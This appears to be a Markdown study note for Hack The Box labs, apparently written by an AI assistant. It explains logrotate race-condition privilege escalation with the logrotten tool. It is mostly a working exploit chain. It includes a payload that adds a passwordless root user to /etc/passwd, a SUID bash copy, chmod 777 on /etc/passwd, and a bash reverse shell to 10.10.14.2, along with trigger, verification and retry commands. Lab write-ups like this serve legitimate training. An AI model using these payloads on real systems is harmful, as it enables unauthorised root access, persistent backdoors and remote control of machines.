```markdown
# Logrotate Privilege Escalation

**Tags:** #privilege-escalation #linux #logrotate #race-condition #hack-the-box
**Related:** [[Cron Job Abuse]], [[Linux Privilege Escalation Overview]]

---

## 🧹 The Core Concept: The Blindfolded Janitor

> [!info] The Analogy
> Imagine a blindfolded janitor (`logrotate`) with Master Keys (`root`) who comes every day to manage trash cans (log files). His rulebook says: *"Go to `/home/user/backups/`, find `access.log`, and **create** a new empty file."*
> 
> **The Trick:** Right before he arrives, you move the real `backups` folder aside and replace it with a **fake door** (symlink) pointing to `/etc/bash_completion.d/`. The blindfolded janitor walks through the fake door and "creates" the file inside the CEO's office. Because he has Master Keys, the file is created with root permissions.

---

## ⚠️ Requirements for Exploitation

All three conditions **must** be met:

1. **Write Access:** You must have write permissions to a log file or its parent directory
2. **Root Execution:** `logrotate` must run as root (default for system cron jobs)
3. **Vulnerable Version:** Check with `logrotate --version`
   - Vulnerable: `3.8.6`, `3.11.0`, `3.15.0`, `3.18.0` (and below `3.15.1`)

---

## 🚀 The Working Exploit Chain (Tested & Verified)

### Step 1: Verify the Setup

**Check logrotate version:**
```bash
logrotate --version
```

**Check the config uses `create` directive:**
```bash
grep -E "create|compress" /etc/logrotate.conf | grep -v "#"
```
*(If it says `create`, use the exploit as-is. If `compress`, add `-c` flag to logrotten)*

**Find writable log files:**
```bash
find / -writable -type f 2>/dev/null | grep log
```

**Verify the log file is in logrotate config:**
```bash
grep -r "backups" /etc/logrotate*
```

---

### Step 2: Create the Payload

> [!success] Best Payload: Add Backdoor User
> Reverse shells often die immediately when triggered by logrotate/bash_completion because they need an interactive TTY. This payload makes a **permanent change** to the filesystem.

```bash
cat > ./logrotten/payload << 'EOF'
if [ `id -u` -eq 0 ]; then
bash -c "echo 'icarus::0:0:root:/root:/bin/bash' >> /etc/passwd"
fi
EOF
```

**What this does:**
- Checks if running as root (`id -u` equals 0)
- Adds user `icarus` with UID 0 (root) and NO password (the `::` means empty password field)
- Gives permanent root access via `su icarus`

---

### Step 3: Prepare the Trap

**Download and compile logrotten:**
```bash
git clone https://github.com/whotwagner/logrotten.git
cd logrotten
gcc logrotten.c -o logrotten
```

**Apply the "IppSec Trick"** (forces logrotate to process the file):
```bash
cp /home/htb-student/backups/access.log.1 /home/htb-student/backups/access.log
```

> [!warning] Critical: Use ABSOLUTE Paths
> Always use absolute paths (e.g., `/home/htb-student/backups/access.log`), NOT relative paths like `./backups/access.log`. The race condition fails if paths don't match exactly.

---

### Step 4: Run the Exploit

```bash
./logrotten -p ./payload /home/htb-student/backups/access.log
```

**Expected output:**
```
Waiting for rotating /home/htb-student/backups/access.log...
Renamed /home/htb-student/backups with /home/htb-student/backups2 and created symlink to /etc/bash_completion.d
Waiting 1 seconds before writing payload...
Done!
```

> [!tip] If You Don't See "Done!"
> The exploit timed out. This means logrotate never ran. Either:
> - The file isn't in the logrotate config
> - You need to wait for the cron job (could be daily)
> - You need to manually trigger it (if you have sudo access)

---

### Step 5: Trigger the Payload

The trap is set. Now you need to trigger `/etc/bash_completion.d/` to execute.

**Method 1: SSH Login (Most Reliable)**
```bash
ssh htb-student@<TARGET_IP>
```
*(When you log in, bash automatically reads `/etc/bash_completion.d/` and executes your payload)*

**Method 2: Wait for Cron**
If there's a custom timer running logrotate every minute, the payload might auto-trigger.

---

### Step 6: Claim Root Access

```bash
su icarus
# Press Enter (no password needed)

id
# uid=0(root) gid=0(root) groups=0(root)
```

---

## 🔧 Troubleshooting (From Real HTB Experience)

### Problem: Shell Keeps Dying
**Symptom:** You get a reverse shell but it immediately disconnects.

**Cause:** Reverse shells need an interactive TTY. When triggered by background processes (logrotate, bash_completion), they crash.

**Solution:** Use the backdoor user payload instead of a reverse shell.

---

### Problem: Exploit Says "Done!" But Nothing Happens
**Symptom:** You see "Done!" but no shell or backdoor user is created.

**Checklist:**
1. ✅ Did you use absolute paths?
2. ✅ Is the log file actually in `/etc/logrotate.conf` or `/etc/logrotate.d/*`?
3. ✅ Did you trigger bash_completion by logging in via SSH?
4. ✅ Check if the payload file exists: `ls -la /etc/bash_completion.d/`

---

### Problem: Need to Reset Between Attempts
**Symptom:** You ran the exploit, it failed, and now you can't run it again.

**Solution:** The exploit creates a symlink that needs to be cleaned up.
```bash
# Remove the broken symlink
rm -rf /home/htb-student/backups

# Restore the original folder
mv /home/htb-student/backups2 /home/htb-student/backups

# Re-apply the IppSec trick
cp /home/htb-student/backups/access.log.1 /home/htb-student/backups/access.log

# Run exploit again
./logrotten -p ./payload /home/htb-student/backups/access.log
```

---

## 🎯 Alternative Payloads

### SUID Bash Binary
```bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
```
**Usage:** `/tmp/rootbash -p`

### Make /etc/passwd Writable
```bash
chmod 777 /etc/passwd
```
**Then manually add:** `echo 'hacker::0:0:root:/root:/bin/bash' >> /etc/passwd`

### Reverse Shell (If You Must)
```bash
bash -i >& /dev/tcp/10.10.14.2/9001 0>&1
```
> [!warning] Reverse Shells Are Unreliable
> Only use this if you have a way to keep the connection alive (like a custom script that respawns the shell).

---

## 🔍 Verification Commands

**Check if trap was set:**
```bash
ls -la /etc/bash_completion.d/
```

**Verify backdoor user was created:**
```bash
grep icarus /etc/passwd
```

**Check logrotate config:**
```bash
grep -r "backups" /etc/logrotate*
```

**Force logrotate manually (if you have sudo):**
```bash
sudo logrotate -f /etc/logrotate.conf
```

---

## 💡 Key Takeaways

1. **Logrotate runs as root** via cron jobs (usually daily, but can be custom)
2. **Race condition** allows you to trick it into writing files in wrong locations
3. **Symlink trick** redirects the file creation to a sensitive directory
4. **`/etc/bash_completion.d/`** auto-executes scripts on login
5. **Permanent changes** (like adding users) are more reliable than reverse shells
6. **Absolute paths** are critical for the race condition to work
7. **Reset between attempts** by cleaning up symlinks

---

## 📚 Resources

- [logrotten GitHub](https://github.com/whotwagner/logrotten)
- [HackTricks - Logrotate Exploitation](https://book.hacktricks.xyz/linux-unix/privilege-escalation#logrotate-exploitation)
- [Ivan's IT Blog - HTB Book Walkthrough](https://ivanitlearning.wordpress.com/2021/04/17/hackthebox-book/)
```

This combines the theoretical understanding with all the practical lessons you learned through trial and error. It's structured so you can quickly reference it during HTB machines!